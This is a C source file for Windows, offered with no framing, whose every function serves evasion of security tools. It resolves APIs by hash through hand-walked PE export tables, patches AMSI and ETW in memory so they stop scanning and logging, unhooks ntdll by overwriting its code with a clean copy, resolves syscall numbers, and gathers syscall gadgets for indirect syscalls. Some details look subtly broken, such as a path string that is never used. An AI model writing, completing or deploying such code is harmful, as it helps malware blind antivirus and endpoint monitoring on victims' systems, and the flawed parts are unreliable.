#include <windows.h>
#include <stdlib.h>
#include <string.h>
#include <intrin.h>


static unsigned long _hash_string(const char* str) {
    unsigned long h = 5381;
    int c;
    while ((c = *str++)) h = ((h << 5) + h) + c;
    return h;
}

static void* _resolve_export(void* module, unsigned long hash_target) {
    if (!module) return 0;

    unsigned char* base = (unsigned char*)module;
    unsigned int dos_sig = *(unsigned int*)base;
    if (dos_sig != 0x5A4D) return 0;

    unsigned int nt_offset = *(unsigned int*)(base + 0x3C);
    if (nt_offset > 1024) return 0;

    unsigned int nt_sig = *(unsigned int*)(base + nt_offset);
    if (nt_sig != 0x4550) return 0;

    unsigned char* nt_hdr = base + nt_offset;
    unsigned int exp_rva = *(unsigned int*)(nt_hdr + 0x88);
    if (!exp_rva) return 0;

    unsigned char* exp_dir = base + exp_rva;
    unsigned int num_names = *(unsigned int*)(exp_dir + 0x18);
    unsigned char* names_ptr = base + *(unsigned int*)(exp_dir + 0x20);
    unsigned char* funcs_ptr = base + *(unsigned int*)(exp_dir + 0x1C);
    unsigned short* ords_ptr = (unsigned short*)(base + *(unsigned int*)(exp_dir + 0x24));

    for (unsigned int i = 0; i < num_names; i++) {
        unsigned char* name_addr = base + *(unsigned int*)(names_ptr + (i * 4));
        if (_hash_string((const char*)name_addr) == hash_target) {
            unsigned short ord = ords_ptr[i];
            return (void*)(base + *(unsigned int*)(funcs_ptr + (ord * 4)));
        }
    }

    return 0;
}


static void* _get_amsi_module(void) {
    void* h = GetModuleHandleA("amsi.dll");
    if (!h) {
        h = LoadLibraryA("amsi.dll");
        if (!h) return 0;
    }
    return h;
}


static void* _get_ntdll_base(void) {
    #if defined(_WIN64)
    void* peb = (void*)__readgsqword(0x60);
    #else
    void* peb = (void*)__readfsdword(0x30);
    #endif

    if (!peb) return 0;

    void** ldr_ptr = (void**)((unsigned char*)peb + 0x18);
    void* ldr = *ldr_ptr;
    if (!ldr) return 0;

    void** list_ptr = (void**)((unsigned char*)ldr + 0x20);
    void* list_head = *list_ptr;
    void** entry = (void**)list_head;

    if (!entry || entry == (void**)list_head) return 0;
    entry = *(void***)entry;
    if (!entry || entry == (void**)list_head) return 0;

    return *(void**)((unsigned char*)entry + 0x20);
}


static void* _find_section(void* base, const char* name) {
    unsigned char* dos_hdr = (unsigned char*)base;
    unsigned int e_lfanew = *(unsigned int*)(dos_hdr + 0x3C);
    if (e_lfanew > 1024 || e_lfanew < 64) return 0;

    unsigned char* nt_hdr = dos_hdr + e_lfanew;
    unsigned short num_sections = *(unsigned short*)(nt_hdr + 6);

    unsigned char* sec_hdr = nt_hdr + 24 + 96;

    for (unsigned short i = 0; i < num_sections; i++) {
        int match = 1;
        for (int j = 0; j < 8; j++) {
            if (!name[j]) break;
            if (sec_hdr[i * 40 + j] != name[j]) {
                match = 0;
                break;
            }
        }
        if (match) return sec_hdr + (i * 40);
    }
    return 0;
}


int _patch_amsi(void) {
    void* amsi_base = _get_amsi_module();
    if (!amsi_base) return 1;

    void* target = _resolve_export(amsi_base, 0x29FCD18EU);
    if (!target) return 0;

    unsigned long old_protect = 0;
    if (!VirtualProtect(target, 16, PAGE_EXECUTE_READWRITE, &old_protect))
        return 0;

    unsigned char* patch_ptr = (unsigned char*)target;
    patch_ptr[0] = 0xB8u;
    *(unsigned int*)(patch_ptr + 1) = 0x80070057u;
    patch_ptr[5] = 0xC3u;

    unsigned long tmp_protect = 0;
    VirtualProtect(target, 16, old_protect, &tmp_protect);

    void* ntdll = _get_ntdll_base();
    if (ntdll) {
        typedef int (NTAPI *fn_flush)(void*, void*, unsigned long);
        fn_flush flush_fn = (fn_flush)_resolve_export(ntdll, 0x80183ADFU);
        if (flush_fn) flush_fn((void*)-1, target, 16);
    }

    return 1;
}


int _patch_etw(void) {
    void* ntdll = _get_ntdll_base();
    if (!ntdll) return 0;

    void* target = _resolve_export(ntdll, 0x24A8D022U);
    if (!target) return 0;

    unsigned long old_protect = 0;
    if (!VirtualProtect(target, 16, PAGE_EXECUTE_READWRITE, &old_protect))
        return 0;

    unsigned char* patch_ptr = (unsigned char*)target;
    patch_ptr[0] = 0xB8u;
    *(unsigned int*)(patch_ptr + 1) = 0xC0000022u;
    patch_ptr[5] = 0xC3u;

    unsigned long tmp_protect = 0;
    VirtualProtect(target, 16, old_protect, &tmp_protect);

    typedef int (NTAPI *fn_flush)(void*, void*, unsigned long);
    fn_flush flush_fn = (fn_flush)_resolve_export(ntdll, 0x80183ADFU);
    if (flush_fn) flush_fn((void*)-1, target, 16);

    return 1;
}


int _unhook_ntdll(void) {
    void* ntdll = _get_ntdll_base();
    if (!ntdll) return 0;

    typedef int (NTAPI *fn_open)(void*, unsigned long, void*);
    typedef int (NTAPI *fn_map)(void*, void*, void**, unsigned long, unsigned long, void*, unsigned long, unsigned long, unsigned long, unsigned long);
    typedef int (NTAPI *fn_unmap)(void*, void*);
    typedef int (NTAPI *fn_close)(void*);

    fn_open open_fn = (fn_open)_resolve_export(ntdll, 0x17CFA34EU);
    fn_map map_fn = (fn_map)_resolve_export(ntdll, 0x231F196AU);
    fn_unmap unmap_fn = (fn_unmap)_resolve_export(ntdll, 0x595014ADU);
    fn_close close_fn = (fn_close)_resolve_export(ntdll, 0x8B8E133DU);

    if (!open_fn || !map_fn || !unmap_fn || !close_fn) return 0;

    wchar_t path[] = L"\\KnownDlls\\ntdll.dll";

    void* section = 0;
    if (!open_fn(&section, 0x00000020, 0)) return 0;

    void* clean_ntdll = 0;
    unsigned long view_size = 0;
    if (!map_fn(section, (void*)-1, &clean_ntdll, 0, 0, 0, &view_size, 0, 0, 0x02)) {
        close_fn(section);
        return 0;
    }

    void* text_sec = _find_section(ntdll, ".text");
    void* clean_sec = _find_section(clean_ntdll, ".text");

    if (!text_sec || !clean_sec) {
        unmap_fn((void*)-1, clean_ntdll);
        close_fn(section);
        return 0;
    }

    unsigned long text_size = *(unsigned int*)((unsigned char*)text_sec + 8);
    void* text_addr = (void*)((unsigned char*)ntdll + *(unsigned int*)((unsigned char*)text_sec + 12));
    void* clean_addr = (void*)((unsigned char*)clean_ntdll + *(unsigned int*)((unsigned char*)clean_sec + 12));

    unsigned long old_prot = 0;
    if (!VirtualProtect(text_addr, text_size, PAGE_EXECUTE_READWRITE, &old_prot)) {
        unmap_fn((void*)-1, clean_ntdll);
        close_fn(section);
        return 0;
    }

    CopyMemory(text_addr, clean_addr, text_size);

    unsigned long tmp_prot = 0;
    VirtualProtect(text_addr, text_size, old_prot, &tmp_prot);

    unmap_fn((void*)-1, clean_ntdll);
    close_fn(section);

    return 1;
}


int _resolve_ssn(void* ntdll, const char* func_name, unsigned short* ssn) {
    if (!ntdll || !func_name || !ssn) return 0;

    unsigned char* base = (unsigned char*)ntdll;
    unsigned int dos_sig = *(unsigned int*)base;
    if (dos_sig != 0x5A4D) return 0;

    unsigned int nt_offset = *(unsigned int*)(base + 0x3C);
    unsigned int nt_sig = *(unsigned int*)(base + nt_offset);
    if (nt_sig != 0x4550) return 0;

    unsigned char* nt_hdr = base + nt_offset;
    unsigned int exp_rva = *(unsigned int*)(nt_hdr + 0x88);
    if (!exp_rva) return 0;

    unsigned char* exp_dir = base + exp_rva;
    unsigned int num_names = *(unsigned int*)(exp_dir + 0x18);
    unsigned char* names_ptr = base + *(unsigned int*)(exp_dir + 0x20);
    unsigned char* funcs_ptr = base + *(unsigned int*)(exp_dir + 0x1C);
    unsigned short* ords_ptr = (unsigned short*)(base + *(unsigned int*)(exp_dir + 0x24));

    for (unsigned int i = 0; i < num_names; i++) {
        unsigned char* name_addr = base + *(unsigned int*)(names_ptr + (i * 4));

        int match = 1;
        unsigned int j = 0;
        while (func_name[j] && name_addr[j]) {
            if (func_name[j] != name_addr[j]) {
                match = 0;
                break;
            }
            j++;
        }

        if (!match || func_name[j] != 0 || name_addr[j] != 0) continue;

        unsigned short ord = ords_ptr[i];
        unsigned char* func_addr = base + *(unsigned int*)(funcs_ptr + (ord * 4));

        unsigned char opcode_1 = func_addr[0];
        unsigned char opcode_2 = func_addr[1];

        if (opcode_1 == 0x4C && opcode_2 == 0x8B) {
            unsigned char ssn_byte = func_addr[4];
            unsigned char check_byte = func_addr[5];

            if (check_byte == 0xC3 || (check_byte == 0x90 && func_addr[6] == 0xC3)) {
                *ssn = (unsigned short)ssn_byte;
                return 1;
            }
        }
    }

    return 0;
}


void** _build_gadget_pool(void* ntdll, unsigned int* count) {
    if (!ntdll || !count) return 0;

    void** pool = (void**)malloc(256 * sizeof(void*));
    if (!pool) return 0;

    unsigned char* base = (unsigned char*)ntdll;
    unsigned char* text_start = base + 0x1000;
    unsigned char* text_end = base + 0x100000;
    unsigned int found = 0;

    for (unsigned char* ptr = text_start; ptr < text_end - 2; ptr++) {
        if (ptr[0] == 0x0F && ptr[1] == 0x05 && ptr[2] == 0xC3) {
            if (found < 256) {
                pool[found] = (void*)ptr;
                found++;
            }
        }
    }

    *count = found;
    return pool;
}
